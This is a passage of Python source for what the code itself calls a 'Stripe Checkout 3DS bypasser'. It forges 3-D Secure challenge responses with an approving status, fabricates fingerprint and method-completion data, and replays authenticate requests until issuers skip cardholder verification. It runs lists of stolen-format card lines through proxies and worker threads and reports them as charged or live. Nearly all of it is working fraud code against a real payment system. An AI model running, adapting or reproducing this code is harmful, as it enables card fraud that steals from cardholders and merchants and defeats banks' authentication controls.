            "session_data": session_data, "notify": url}


def _stripe_3ds_challenge_complete(sess, headers, source, final_cres, pk):
    """POST the CRes to Stripe — the call the SPA makes on challenge completion.

    Payload mirrors the SPA's apiClient call: `{source, final_cres, key,
    _stripe_version}` plus the optional one_click_authn_* fields. The version
    must NOT also be sent as a header (the API rejects both). `final_cres` is
    the once-decoded CRes JSON string, exactly what the challenge iframe hands
    the controller after `atob()`.
    """
    # The SPA passes its apiClient `authData` as request data, so `key` and
    # `_stripe_version` ride in the body exactly like they do on authenticate.
    data = {"source": source, "final_cres": final_cres,
            "key": pk, "_stripe_version": _STRIPE_VERSION}
    hdrs = dict(headers)
    # The API rejects specifying the version twice: authData carries it in the
    # body, so the header must not also be set.
    hdrs.update({
        "Authorization": "Bearer " + pk,
    })
    try:
        _dbg("challenge_complete.post", source=source, cres=final_cres)
        # The SPA retries HTTP 400 (server has not settled the challenge yet):
        # 1 s delay, max 3 attempts, nothing else is retried.
        for attempt in range(3):
            _dump(f"challenge_complete_request_{attempt + 1}", json.dumps({
                "url": "https://api.stripe.com/v1/3ds2/challenge_complete",
                "headers": {k: v for k, v in hdrs.items() if k.lower() in
                            ("authorization", "stripe-version", "content-type", "user-agent")},
                "data": data,
            }, indent=2))
            r = sess.post(
                "https://api.stripe.com/v1/3ds2/challenge_complete",
                data=data, headers=hdrs, timeout=60,
            )
            _dump(f"challenge_complete_response_{attempt + 1}", getattr(r, "text", "") or "")
            if getattr(r, "status_code", 0) != 400 or attempt == 2:
                break
            _dbg("challenge_complete.retry", attempt=attempt + 1,
                 body=(getattr(r, "text", "") or "")[:120])
            time.sleep(1.0)
        out = r.json()
    except Exception as e:
        logger.warning("challenge_complete failed: %s", e)
        return None
    _dbg("challenge_complete.answer", status=getattr(r, "status_code", 0),
         state=(out or {}).get("state") if isinstance(out, dict) else None,
         error=(out or {}).get("error") if isinstance(out, dict) else None)
    return out


def _stripe_source_cancel(sess, headers, pi_id, source, pk):
    """Best-effort paymentIntents.sourceCancel for a truly abandoned challenge.

    The SPA sends form `{source, key}`; use the same Bearer auth style as
    challenge_complete. Never raises into the card result path.
    """
    data = {"source": source, "key": pk}
    hdrs = dict(headers)
    hdrs["Authorization"] = "Bearer " + pk
    _dbg("source_cancel", pi=pi_id, source=source)
    try:
        r = sess.post(
            f"https://api.stripe.com/v1/payment_intents/{pi_id}/source_cancel",
            data=data, headers=hdrs, timeout=30,
        )
        out = r.json()
    except Exception as e:
        logger.warning("source_cancel failed: %s", e)
        _dbg("source_cancel", pi=pi_id, source=source, err=e)
        return None
    _dbg("source_cancel", pi=pi_id, source=source,
         status=getattr(r, "status_code", 0),
         pi_status=out.get("status") if isinstance(out, dict) else None,
         error=out.get("error") if isinstance(out, dict) else None)
    return out


def _fp_shape(fp_data):
    """Normalize `fingerprintData` to what stripe.js actually forwards.

    When the ACS page runs no trampoline of its own (Arcot's riskminder JS), we
    echo the method data to the hook ourselves and Stripe bounces it back, so
    the captured payload is just our own method data. The real client hands on
    the postMessage `data` string as-is; keep that string instead of wrapping
    it in the trampoline envelope.
    """
    if not fp_data:
        return fp_data
    try:
        data = json.loads(fp_data).get("data") or ""
        inner = json.loads(base64.b64decode(data + "=" * (-len(data) % 4)))
    except Exception:
        return fp_data
    if isinstance(inner, dict) and inner.get("threeDSMethodNotificationURL"):
        return data
    return fp_data


def _fp_data_value(fp_data):
    """`browser.fingerprintData` is a JSON object in the real payload."""
    if not fp_data:
        return None
    try:
        return json.loads(fp_data)
    except Exception:
        return fp_data


def _browser_payload(data, ua_str, attempted, comp_ind, fp_data=None, window=None):
    """Build the exact `browser` JSON stripe.js serializes for authenticate.

    Field order and literals mirror `ctrl_pretty.js:53026-53038`; only
    `challengeWindowSize` has tiers and only the method result varies.
    """
    screen_w = int(data.get("screen_w") or 0)
    # stripe.js tiers on innerWidth, not screen.width. A maximized browser
    # fills the screen width, so screen_w is the best deterministic proxy;
    # subtracting scrollbars would misclassify exact tier breakpoints.
    # The JSON key is always emitted, None -> null.
    inner_w = max(320, screen_w)
    if window is False:
        window_size = None
    elif window is not None:
        window_size = window
    elif os.environ.get("STRIPE_WORKER_AUTH") == "1":
        # worker.js HAR: challengeWindowSize null
        window_size = None
    elif data.get("fullscreen_override"):
        window_size = "05"
    elif inner_w < 390:
        window_size = "01"
    elif inner_w < 500:
        window_size = "02"
    elif inner_w < 600:
        window_size = "03"
    elif inner_w < 768:
        window_size = "04"
    else:
        window_size = "05"

    # Explicit test override. Invalid/empty values leave the deterministic
    # automatic/argument result above; the field itself is never omitted.
    forced = os.environ.get("STRIPE_CHALLENGE_WINDOW")
    if forced is not None:
        forced = forced.strip().lower()
        if forced == "null":
            window_size = None
        elif forced in ("01", "02", "03", "04", "05"):
            window_size = forced
    return json.dumps({
        "fingerprintAttempted": attempted,
        # Real client forwards the ACS trampoline message it received in the
        # fingerprint frame — an object {type:"3ds2-trampoline", data:<b64>}
        # (postMessage payload), null only when the frame never completed.
        "fingerprintData": _fp_data_value(fp_data),
        "challengeWindowSize": window_size,
        "threeDSCompInd": comp_ind,
        "browserJavaEnabled": False,
        "browserJavascriptEnabled": True,
        "browserLanguage": data.get("browser_lang", "en-US"),
        "browserColorDepth": str(data.get("color_depth") or "24"),
        "browserScreenHeight": str(data.get("screen_h") or 864),
        "browserScreenWidth": str(data.get("screen_w") or 1536),
        "browserTZ": data.get("browser_tz", "300"),
        "browserUserAgent": ua_str,
    })


def _fp_method_hook(sess, merchant, source, stid, headers):
    """Synthetic 3DS Method completion on Stripe's own fingerprint hook.

    Used only when the transaction has no `three_ds_method_url`. The payload is
    the bundle's own shape (`{threeDSServerTransID}` base64); the hook answers
    with a trampoline page when it recorded it. Returns the base64 payload, or
    "" when the hook did not accept it.
    """
    if not (merchant and source and stid):
        return ""
    md = base64.b64encode(json.dumps(
        {"threeDSServerTransID": stid}, separators=(",", ":")).encode()).decode()
    hdrs = dict(headers)
    hdrs.update({
        "content-type": "application/x-www-form-urlencoded",
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "origin": "https://js.stripe.com",
        "referer": "https://js.stripe.com/",
    })
    try:
        _dump("fp_hook_request", json.dumps({"url": f"https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{source}", "threeDSMethodData": md}, indent=2))
        r = sess.post(
            f"https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{source}",
            data={"threeDSMethodData": md}, headers=hdrs, timeout=30,
        )
    except Exception as e:
        _dbg("bypass.fp_hook", ok=False, err=e)
        return ""
    body = getattr(r, "text", "") or ""
    _dump("fp_hook_reply", body)
    if not (200 <= getattr(r, "status_code", 500) < 400) or not _extract_trampoline(body):
        _dbg("bypass.fp_hook", ok=False, status=getattr(r, "status_code", 0),
             bytes=len(body))
        return ""
    _dbg("bypass.fp_hook", ok=True, status=getattr(r, "status_code", 0),
         bytes=len(body))
    return md


def _needs_otp_prompt(walk):
    """Whether a reached gate needs the operator's passcode.

    SPA gates (Capital One) have a synthetic `kind:"spa"` form and auto-resolve
    through the dummy-code validate -> ERROR CRes -> attempted chain; prompting
    for a passcode there only blocks the automatic path. Set STRIPE_SPA_OTP=1
    to force the prompt (e.g. to try a genuine code). HTML gates (apata, MDES,
    Cardinal, Arcot) always prompt on a TTY.
    """
    form = (walk or {}).get("otp_form") or {}
    if not walk or walk.get("outcome") != "otp_required" or not form:
        return False
    if form.get("kind") == "spa" and os.environ.get("STRIPE_SPA_OTP") != "1":
        return False
    return True


def bypass_3ds_co(data):
    source = data["source"]
    pk = data["pk"]
    pi_id = data["pi_id"]
    secret = data["secret"]
    ua_str = data["ua_str"]
    proxy = data.get("proxy")

    sess = _build_session(proxy)
    _dbg("bypass.start", pi=pi_id, source=source, proxy=bool(proxy),
         merchant=data.get("merchant"), method_url=data.get("method_url"),
         skip_fp=bool(data.get("skip_fingerprint")),
         reauth=os.environ.get("STRIPE_REAUTH", "1"))
    accept_language = data.get("accept_language") or (data.get("browser_lang", "en-US") + ",en;q=0.9")
    sess.headers.update({
        "User-Agent": ua_str,
        "Accept-Language": accept_language,
    })
    headers = _3ds_headers(
        data.get("browser_lang", "en-US"),
        ua_str,
        data.get("ch_platform", '"Windows"'),
        bool(data.get("mobile")),
    )
    if data.get("cookies"):
        headers["cookie"] = data["cookies"]
        sess.headers["Cookie"] = data["cookies"]

    def browser_json(attempted, comp_ind, fp_data=None, window=None):
        return _browser_payload(data, ua_str, attempted, comp_ind, fp_data, window)

    # The payatt_ attempt allows exactly ONE authenticate call — the order
    # matters. Match stripe.js exactly: run the 3DS method (hidden-iframe POST
    # to the ACS) first when a method URL exists, then a single authenticate.
    # The SPA hard-codes threeDSCompInd:"Y" on authenticate (never "U") and
    # always carries frontend_execution telemetry.
    method_url = data.get("method_url") or ""
    max_timeout = data.get("max_timeout")
    fingerprint_data = ""
    # fingerprintAttempted mirrors whether the method frame was actually run
    # (skip_method short-circuits it, same as the SPA).
    attempted = bool(method_url) and not data.get("skip_fingerprint")
    if data.get("skip_fingerprint"):
        # optimizations.skip_method — the SPA skips the frame entirely
        fe = frontend_execution("skipped")
    elif method_url:
        started = int(time.time() * 1000)
        try:
            ok, captured, fingerprint_data = _run_3ds_method(
                sess,
                method_url,
                data.get("server_tid") or "",
                ua_str,
                "https://js.stripe.com/",
                data.get("accept_language") or "en-US,en;q=0.9",
                data.get("merchant", ""),
                data.get("source", ""),
                device=data,
            )
        except Exception as e:
            logger.warning("3ds method call raised: %s", e)
            fe = frontend_execution("errored", started, int(time.time() * 1000), max_timeout)
        else:
            if ok:
                logger.debug("3ds method ok captured=%s fp_data=%d", captured, len(fingerprint_data))
                fe = frontend_execution("captured", started, int(time.time() * 1000), max_timeout)
                time.sleep(random.uniform(0.8, 1.8))
            else:
                # method frame failed/timed out — the SPA still authenticates with Y
                fe = frontend_execution("timed_out", started, int(time.time() * 1000), max_timeout)
    else:
        fe = frontend_execution("not_supported")

    extra = {"frontend_execution": fe}
    auth_version = None
    if os.environ.get("STRIPE_WORKER_AUTH") == "1":
        # worker.js v5 authenticate: claims the method completed even without a
        # method URL, fabricates b64({threeDSServerTransID}) as fingerprintData,
        # null challenge window, API version 2020-08-27, no spc/webAuthn.
        stid = data.get("server_tid") or ""
        if not fingerprint_data and stid:
            fingerprint_data = base64.b64encode(json.dumps(
                {"threeDSServerTransID": stid}, separators=(",", ":")).encode()).decode()
        attempted = True
        if not method_url:
            started = int(time.time() * 1000)
            time.sleep(2.8)
            fe = frontend_execution("captured", started, int(time.time() * 1000),
                                    max_timeout or 8)
            extra["frontend_execution"] = fe
        extra.update({
            "one_click_authn_device_support[spc_eligible]": "false",
            "one_click_authn_device_support[webauthn_eligible]": "false",
        })
        auth_version = os.environ.get("STRIPE_WORKER_VERSION", "2020-08-27")
    tds = _stripe_3ds_authenticate(
        sess, headers, source, browser_json(attempted, "Y", fingerprint_data), pk,
        extra=extra, version=auth_version,
    )

    if not isinstance(tds, dict):
        tds = None
    err = tds.get("error") if tds else None
    emv_err = err if isinstance(err, dict) and err.get("errorCode") else None

    state = tds.get("state", "") if tds else ""
    _dbg("bypass.state", state=state, error=err)
    if not state and isinstance(err, dict) and err.get("type") == "invalid_request_error":
        emsg = str(err.get("message") or "")
        elow = emsg.lower()
        if "not supported" in elow or "3d secure 2" in elow:
            # Stripe refuses 3DS2 for this transaction — live capture
            # (2026-11-08, Citizens Bank World Debit 518702) returned this on a
            # FRESH confirm with capture complete: the card's DS program is
            # 3DS1-only enrolled. No client action can force 3DS2; the PI may
            # or may not be burnt, but retrying this source always is.
            return {"status": "dead", "msg": "3DS2 Not Supported (issuer 3DS1-only program)"}
        return {"status": "error", "msg": f"3DS: {emsg or 'authenticate rejected'}"}

    if state == "succeeded":
        got, raw_final, final = _poll_final_pi(sess, headers, pi_id, pk, secret)
        if not got:
            return {"status": "error", "msg": "Final PI status request failed"}
        if final.get("status") == "succeeded":
            return {"status": "charge", "msg": "Payment Successful", "bypassed": True}
        res = _classify(raw_final)
        if res and res["status"] == "live":
            res["bypassed"] = True
            return res
        # 3DS was frictionless-passed; surface the real issuer decline.
        real = _extract_error(final)
        return {"status": "dead", "msg": real if real != "Payment Failed" else "Declined (3DS bypassed)", "bypassed": True}

    if state == "failed":
        # ARes N: the DS answered "not authenticated" instead of challenging.
        # No ACS page exists to walk, but the transaction ids ride in the ARes,
        # so the same forged-CRes route can still try to overturn the verdict
        # (Y first, then the ACS's own N so the issuer decline comes through).
        ares_n = tds.get("ares") or {}
        url = _notify_url(data, tds)
        tds_id = ares_n.get("threeDSServerTransID") or ""
        acs_id = ares_n.get("acsTransID") or ""
        _dbg("bypass.ares_failed", hook=bool(url), ids=bool(tds_id and acs_id))
        if url and tds_id and acs_id:
            ver = {"messageVersion": ares_n.get("messageVersion") or "2.2.0"}
            got = False
            final = {}
            raw_final = ""
            for status_try in ("Y", "N"):
                raw, blob = _forge_cres(tds_id, acs_id, status_try, ver)
                _post_cres(sess, url, blob, headers)
                cr = _stripe_3ds_challenge_complete(sess, headers, source, raw, pk)
                logger.info("challenge_complete (ARes N, %s) -> %s",
                            status_try, json.dumps(cr or {})[:300])
                if (cr or {}).get("state") != "failed":
                    if isinstance(cr, dict) and cr.get("status"):
                        got, raw_final, final = True, json.dumps(cr), cr
                    break
            if not got:
                got, raw_final, final = _poll_final_pi(sess, headers, pi_id, pk, secret)
            if got and final.get("status") == "succeeded":
                return {"status": "charge", "msg": "Payment Successful", "bypassed": True}
            if got:
                res = _classify(raw_final)
                if res and res["status"] == "live":
                    res["bypassed"] = True
                    return res
                if res and res.get("msg") == "3DS Auth Failed":
                    # Authentication did not happen; not a bypass.
                    return res
                if res and res["status"] == "dead" and res.get("msg") not in (
                        "Payment Failed", "Empty response"):
                    res["bypassed"] = True
                    return res
                real = _extract_error(final)
                return {"status": "dead",
                        "msg": real if real != "Payment Failed" else "Declined (3DS ARes N)",
                        "bypassed": True}
        return {"status": "error", "msg": "3DS Bypass Failed"}

    if state == "challenge_required":
        # authenticate stays repeatable while the source is challenge_required
        # (live-verified 4/4 on one payatt source). Probe payload variants that
        # could flip the DS to a frictionless Y without any ACS walk.
        if os.environ.get("STRIPE_REAUTH", "1") != "0":
            stid = data.get("server_tid") or ""
            b64fp = base64.b64encode(json.dumps(
                {"threeDSServerTransID": stid},
                separators=(",", ":")).encode()).decode() if stid else None

            def _apply_variant(t2, label):
                st2 = t2.get("state", "") if isinstance(t2, dict) else ""
                ts2 = (((t2 or {}).get("ares") or {}).get("transStatus")
                       if isinstance(t2, dict) else "")
                _dbg("bypass.reauth", variant=label, state=st2, ts=ts2)
                if st2 != "succeeded" and ts2 not in ("Y", "A"):
                    return None
                got, raw_final, final = _poll_final_pi(sess, headers, pi_id, pk, secret)
                if got and final.get("status") == "succeeded":
                    return {"status": "charge", "msg": "Payment Successful", "bypassed": True}
                if got:
                    res = _classify(raw_final)
                    if res and res["status"] == "live":
                        res["bypassed"] = True
                        return res
                    if res and res.get("msg") == "3DS Auth Failed":
                        return res
                    real = _extract_error(final)
                    return {"status": "dead",
                            "msg": real if real != "Payment Failed" else "Declined (3DS frictionless)",
                            "bypassed": True}
                return {"status": "error", "msg": "Final PI status request failed"}

            # C11: record a synthetic method completion on Stripe's fingerprint
            # hook, then authenticate as if the frame had captured. Hook shape and
            # trampoline check keep the faithful fallback when it is rejected.
            started = int(time.time() * 1000)
            md = ""
            if os.environ.get("STRIPE_FP_HOOK", "1") != "0":
                md = _fp_method_hook(sess, data.get("merchant", ""), source, stid, headers)
            if md:
                time.sleep(random.uniform(0.8, 1.8))
                fe = frontend_execution("captured", started, int(time.time() * 1000),
                                        max_timeout)
                t2 = _stripe_3ds_authenticate(
                    sess, headers, source, browser_json(True, "Y", md), pk,
                    extra={"frontend_execution": fe})
                res2 = _apply_variant(t2, "method_hook")
                if res2:
                    return res2
                if isinstance(t2, dict) and t2.get("state") == "challenge_required":
                    tds = t2

            variants = (
                ("worker", True, b64fp, False, "2020-08-27", "captured"),
                ("timed_out", True, None, False, "2020-08-27", "timed_out"),
            )
            for label, att, fpdata, wnd, ver, outcome in variants:
                ex = {"frontend_execution": frontend_execution(outcome)}
                if label == "worker":
                    ex.update({
                        "one_click_authn_device_support[spc_eligible]": "false",
                        "one_click_authn_device_support[webauthn_eligible]": "false",
                    })
                t2 = _stripe_3ds_authenticate(
                    sess, headers, source,
                    browser_json(att, "Y", fpdata, window=wnd),
                    pk, extra=ex, version=ver)
                res2 = _apply_variant(t2, label)
                if res2:
                    return res2
                if isinstance(t2, dict) and t2.get("state") == "challenge_required":
                    tds = t2  # latest ARes/CReq is the live transaction
        _dbg("bypass.challenge", acs=tds.get("acsURL"), creq=bool(tds.get("creq")),
             mandated=((tds.get("ares") or {}) if isinstance(tds.get("ares"), dict) else {}).get("acsChallengeMandated"))
        # Challenge walker first: many ACS step-up pages complete without user
        # input (device-data-only challenges, auto-submitting CRes forms). Only
        # a page demanding a passcode (or an unrecognized shape) falls through
        # to the unauthenticated finish, then to the human handoff below.
        ares = tds.get("ares") or {}
        acs_url = (ares.get("acsURL") if isinstance(ares, dict) else None) or tds.get("acsURL") or ""
        creq = tds.get("creq") or ""
        walk = None
        if acs_url and creq:
            walk = _walk_3ds_challenge(sess, acs_url, creq, ua_str, accept_language)
            logger.info("challenge walk: outcome=%s hops=%s", walk["outcome"], len(walk["posts"]))
            # Worker-style flash-close: some ACSes settle the intent on their
            # own after the CReq (RBA), with no CRes and no passcode. Give that
            # a short window before touching the challenge at all.
            if (walk["outcome"] != "completed"
                    and os.environ.get("STRIPE_NO_SETTLE") != "1"):
                try:
                    settle_ms = int(os.environ.get("STRIPE_SETTLE_MS", "10000"))
                except ValueError:
                    settle_ms = 10000
                if settle_ms > 0:
                    _dbg("settle.start", ms=settle_ms, walk=walk["outcome"])
                    flash = _poll_pi_window(sess, headers, pi_id, pk, secret, settle_ms)
                    if flash is not None:
                        return _settle_outcome(flash)
            # OTP gate: only a cardholder (or the holder's device) can produce
            # the passcode. On a TTY ask for it right here and keep walking
            # (re-asking while the gate stays open); otherwise hand the
            # challenge file off to the operator. SPA gates are handled by the
            # automatic dummy-code validate below unless STRIPE_SPA_OTP=1.
            if _needs_otp_prompt(walk):
                first = _prompt_otp(pi_id)
                _dbg("bypass.otp_prompt", answer=first)
                if first:
                    seen = {"n": 0}

                    def _next_otp():
                        seen["n"] += 1
                        if seen["n"] == 1:
                            return first
                        return _prompt_otp(pi_id, retry=True)

                    walk = _walk_3ds_challenge(
                        sess, acs_url, creq, ua_str, accept_language, otp=_next_otp
                    )
                    logger.info("challenge walk after OTP: outcome=%s", walk["outcome"])
            if walk["outcome"] != "completed":
                # No passcode (or an unusable gate): finish unauthenticated —
                # CReq + validate session data + forged CRes through the hook.
                finish = _finish_unauthenticated(sess, headers, data, tds, walk)
                if finish:
                    walk = dict(walk, outcome="completed", cres=finish["cres"],
                                finish=finish)
            if walk["outcome"] == "completed" and walk.get("cres"):
                if os.environ.get("STRIPE_FORGE_FROM_WALK") == "1":
                    try:
                        rj = json.loads(walk["cres"])
                        extra = {k: v for k, v in rj.items() if k not in (
                            "transStatus", "messageType", "acsTransID",
                            "threeDSServerTransID")}
                        raw_y, blob_y = _forge_cres(
                            rj.get("threeDSServerTransID"), rj.get("acsTransID"),
                            "Y", extra)
                        _post_cres(sess, _notify_url(data, tds), blob_y, headers,
                                   walk.get("session_data") or "")
                        walk["cres"] = raw_y
                        _dbg("walk.forged_from_walk", raw=raw_y)
                    except Exception as e:
                        _dbg("walk.forged_from_walk_error", err=e)
                # Forward the CRes exactly like the challenge frame does. The API
                # answers with the updated intent (or an error object).
                cr = _stripe_3ds_challenge_complete(sess, headers, source, walk["cres"], pk)
                logger.info("challenge_complete -> %s", json.dumps(cr or {})[:300])
                retry = (walk.get("finish") or {})
                if (cr or {}).get("state") == "failed" and retry.get("real"):
                    # Real-first failed: the DS refused the ACS's own CRes.
                    # Last shot is a forged Y carrying every field of that CRes
                    # (ids and completion marker stay the ACS's).
                    try:
                        rj = json.loads(base64.b64decode(retry["real"]).decode())
                        extra = {k: v for k, v in rj.items() if k not in (
                            "transStatus", "messageType", "acsTransID",
                            "threeDSServerTransID")}
                        raw_y, blob_y = _forge_cres(
                            rj.get("threeDSServerTransID"), rj.get("acsTransID"),
                            "Y", extra)
                        _dbg("challenge_complete.forged_retry", verdict=retry.get("verdict"))
                        _post_cres(sess, retry["hook"], blob_y, headers)
                        cr = _stripe_3ds_challenge_complete(
                            sess, headers, source, raw_y, pk)
                        logger.info("challenge_complete (forged retry) -> %s",
                                    json.dumps(cr or {})[:300])
                    except Exception as e:
                        _dbg("challenge_complete.forged_retry_error", err=e)
                if isinstance(cr, dict) and cr.get("status"):
                    got, raw_final, final = True, json.dumps(cr), cr
                else:
                    got, raw_final, final = _poll_final_pi(sess, headers, pi_id, pk, secret)
                if got and final.get("status") == "succeeded":
                    return {"status": "charge", "msg": "Payment Successful", "bypassed": True}
                if got:
                    res = _classify(raw_final)
                    if res and res["status"] == "live":
                        res["bypassed"] = True
                        return res
                    if res and res.get("msg") == "3DS Auth Failed":
                        return res
                    if res and res["status"] == "dead" and res.get("msg") not in (
                            "Payment Failed", "Empty response"):
                        res["bypassed"] = True
                        return res
                    real = _extract_error(final)
                    return {"status": "dead",
                            "msg": real if real != "Payment Failed" else "Declined (3DS challenge completed)",
                            "bypassed": True}
                return {"status": "error", "msg": "Final PI status request failed"}
        challenge_file = ""
        if acs_url and creq:
            try:
                # pi_id is API-returned — sanitize before it lands in a filename
                safe_id = re.sub(r"[^A-Za-z0-9_-]", "", (pi_id or "3ds"))[:24]
                challenge_file = f"challenge_{safe_id}.html"
                with open(challenge_file, "w", encoding="utf-8") as f:
                    f.write(
                        "<!doctype html><html><body style='font-family:sans-serif'>"
                        f"<p>3DS challenge for {pi_id} — complete it below.</p>"
                        f"<form id='c' method='POST' action='{acs_url}'>"
                        f"<input type='hidden' name='creq' value='{creq}'></form>"
                        "<script>document.getElementById('c').submit();</script>"
                        "</body></html>"
                    )
            except Exception:
                challenge_file = ""
        otp = bool(walk and walk["outcome"] == "otp_required")
        out = {"status": "dead", "msg": "3DS OTP Required" if otp else "3DS Challenge Required"}
        if challenge_file:
            out["challenge_file"] = challenge_file
        if otp:
            # Handoff data: process_card polls the PI while a human completes
            # the challenge file (OTP -> CRes -> hook -> source chargeable).
            out["otp_poll"] = {"pk": pk, "pi_id": pi_id, "secret": secret}
        if (not out.get("otp_poll")
                and os.environ.get("STRIPE_SOURCE_CANCEL") == "1"):
            # No human/poll handoff: mirror the SPA's sourceCancel before
            # returning the abandoned challenge.
            _stripe_source_cancel(sess, headers, pi_id, source, pk)
        return out

    # processing_error / failed / unknown — ACS-side failure (e.g. EMV 101).
    if emv_err:
        code = emv_err.get("errorCode", "")
        desc = emv_err.get("errorDescription") or emv_err.get("errorDetail") or "ACS rejected the 3DS request"
        return {"status": "error", "msg": f"3DS ACS Error {code}: {desc}"}
    return {"status": "error", "msg": "3DS Bypass Failed"}


# ── hCaptcha helpers ──────────────────────────────────────────────────────────

def poll_pi_status(pk, pi_id, pi_secret, proxy=None, fp=None):
    url = f"https://api.stripe.com/v1/payment_intents/{pi_id}?key={pk}&client_secret={pi_secret}&is_stripe_sdk=false"
    headers = {"Accept": "application/json"}
    fp = fp or {}
    if fp.get("ua"):
        headers["User-Agent"] = fp["ua"]
    if fp.get("accept_language"):
        headers["Accept-Language"] = fp["accept_language"]
    if fp.get("cookies"):
        headers["Cookie"] = fp["cookies"]
    try:
        sess = _build_session(proxy)
        if fp.get("ua"):
            sess.headers.update({"User-Agent": fp["ua"], "Accept-Language": fp.get("accept_language", "en-US,en;q=0.9")})
        r = sess.get(url, headers=headers, timeout=15)
        j = r.json()
    except Exception:
        return {"status": "unknown", "msg": "Invalid response"}
    st = j.get("status") or "unknown"
    if st == "succeeded":
        return {"status": "charge", "msg": "Payment Successful"}
    if st == "requires_payment_method":
        lpe = j.get("last_payment_error") or {}
        msg = lpe.get("message") or lpe.get("decline_code") or "Declined"
        msg = str(msg)
        res = _classify(msg)
        return res if res else {"status": "dead", "msg": msg}
    if st == "requires_action":
        return {"status": "waiting", "msg": "Waiting for captcha"}
    if st == "processing":
        return {"status": "processing", "msg": "Processing"}
    return {"status": st, "msg": f"PI status: {st}"}


def make_solve_url(checkout_url, hcaptcha_data=None):
    payload = {}
    if hcaptcha_data:
        payload.update(hcaptcha_data)
    payload.setdefault("checkout_url", checkout_url)
    token = base64.b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode()
    # Solver service is third-party: the ?d= payload carries PI secrets /
    # fingerprint data. Base is env-overridable.
    base = os.environ.get("STRIPE_SOLVE_URL_BASE", "https://captcha-site-kohl.vercel.app/solve")
    return f"{base}?d={token}"


# ── Output helpers (charcoal / white) ───────────────────────────────────────

_PRINT_LOCK = threading.Lock()

# Legacy style names used across the engine -> theme tokens.
_STYLE_ALIASES = {
    "white": "ui.value", "value": "ui.value",
    "cyan": "ui.accent", "accent": "ui.accent",
    "dim": "ui.muted", "muted": "ui.muted",
    "faint": "ui.faint",
    "green": "ui.ok", "ok": "ui.ok",
    "yellow": "ui.warn", "warn": "ui.warn",
    "red": "ui.bad", "bad": "ui.bad",
    "magenta": "ui.info", "blue": "ui.info", "info": "ui.info",
}


def _style(style: str | None) -> str:
    if not style:
        return "ui.value"
    return _STYLE_ALIASES.get(style, style)


def _strip_markup(s: str) -> str:
    """Rich markup -> plain text (fallback path only)."""
    s = s.replace("\\[", "\x00")
    s = re.sub(r"\[/?[A-Za-z0-9_.# ]+\]", "", s)
    return s.replace("\x00", "[")


def _emit(markup: str) -> None:
    """Print pre-styled markup under the print lock."""
    with _PRINT_LOCK:
        if HAVE_RICH:
            console.print(markup)
        else:
            print(_strip_markup(markup))


def log(s: str, style: str = None) -> None:
    """Thread-safe colored print (rich) or plain print fallback."""
    st = _style(style)
    with _PRINT_LOCK:
        if HAVE_RICH:
            console.print(f"[{st}]{_escape(str(s))}[/{st}]")
        else:
            print(s)


def _rule(width: int = 0, style: str = "ui.rule") -> None:
    """A hairline divider sized to the terminal."""
    w = width or (console.width if HAVE_RICH else 78)
    log("  " + _DASH * max(8, w - 4), style)


def _kv(label: str, value: str, width: int = 11) -> None:
    """`label   value` pair — muted fixed-width label, bright value."""
    lab = label.ljust(width)
    if HAVE_RICH:
        _emit(f"  [ui.muted]{_escape(lab)}[/ui.muted][ui.value]{_escape(str(value))}[/ui.value]")
    else:
        print(f"  {lab} {value}")


def _note(text: str, style: str = "ui.faint") -> None:
    """A secondary line hanging off the left gutter."""
    if HAVE_RICH:
        _emit(f"  [{style}]{_ARROW} {_escape(text)}[/{style}]")
    else:
        print(f"  -> {text}")


def ui_banner(trace: str = "") -> None:
    """Top-of-run identity block: brand on the left, trace hint on the right."""
    title = f"STRIPE CHECKOUT {_DOT} 3DS BYPASSER"
    right = f"trace {_ARROW} {trace}" if trace else f"debug {_ARROW} -d"
    width = console.width if HAVE_RICH else 78
    gap = max(2, width - 4 - len(title) - len(right))
    if HAVE_RICH:
        _emit(f"  [ui.brand]{_escape(title)}[/ui.brand]" + " " * gap
              + f"[ui.faint]{_escape(right)}[/ui.faint]")
    else:
        print(f"  {title}" + " " * gap + right)
    _rule()


def ui_session(session: dict, workers: int, proxies: list) -> None:
    """Merchant / session facts, one muted pair per line."""
    amt = _format_amount(session.get("amount"), session.get("currency", "USD"))
    _kv("merchant", session.get("merchant", "?"))
    _kv("product", session.get("product", "?"))
    _kv("amount", amt)
    _kv("session", f"{session.get('cs', '')[:26]}{_ELLIP}  "
                   f"{session.get('pk', '')[:18]}{_ELLIP}")
    egress = f"{len(proxies)} proxy" if proxies else "direct"
    _kv("egress", f"{egress} {_DOT} {workers} worker(s)")


def _status_style(rec: dict) -> str:
    """Colour of a result: a bypass is a win even when the issuer declines."""
    st = rec.get("status")
    if rec.get("bypassed"):
        return "ui.ok" if st == "charge" else "ui.warn"
    return STATUS_STYLE.get(st, "ui.value")


def _pan(card: str) -> str:
    """Just the PAN digits out of a `cc|mm|yy|cvv` line."""
    first = re.split(r"[|:]", (card or "").strip())[0]
    return re.sub(r"\D", "", first)


def _mask_card(card: str) -> str:
    """`•••• 0081` — the live stream never prints a full PAN."""
    digits = _pan(card)
    if len(digits) >= 4:
        return f"{_MASK * 4} {digits[-4:]}"
    return card or ""


STATUS_STYLE = {
    "charge": "ui.ok",
    "live": "ui.warn",
    "dead": "ui.bad",
    "error": "ui.bad",
    "timeout": "ui.faint",
    "captcha": "ui.info",
}
STATUS_LABEL = {
    "charge": "CHARGED",
    "live": "LIVE",
    "dead": "DECLINED",
    "error": "ERROR",
    "timeout": "TIMEOUT",
    "captcha": "CAPTCHA",
}


def _bypass_label(rec: dict) -> str:
    st = rec.get("status", "")
    if not rec.get("bypassed"):
        return STATUS_LABEL.get(st, (st or "?").upper())
    base = {
        "charge": "CHARGED",
        "live": "LIVE",
        "dead": "DECLINED",
    }.get(st, "DECLINED")
    return f"BYPASSED {_DOT} {base}" if st != "charge" else base


def _mask_proxy(proxy: str) -> str:
    """Hide credentials in a proxy URL for console display."""
    if not proxy:
        return ""
    m = re.match(r"^([a-zA-Z][a-zA-Z0-9+.\-]*://)([^@/]+)@(.+)$", proxy)
    if m:
        return f"{m.group(1)}***@{m.group(3)}"
    return proxy


# ── Input helpers ────────────────────────────────────────────────────────────

def normalize_proxy(raw: str) -> str | None:
    """Mirror proxy.format_proxy, plus pass-through for already-schemed URLs."""
    raw = (raw or "").strip()
    if not raw:
        return None
    if re.match(r"^[a-zA-Z][a-zA-Z0-9+.\-]*://", raw):
        return raw  # http://user:pass@host:port  |  socks5://…
    parts = raw.split(":")
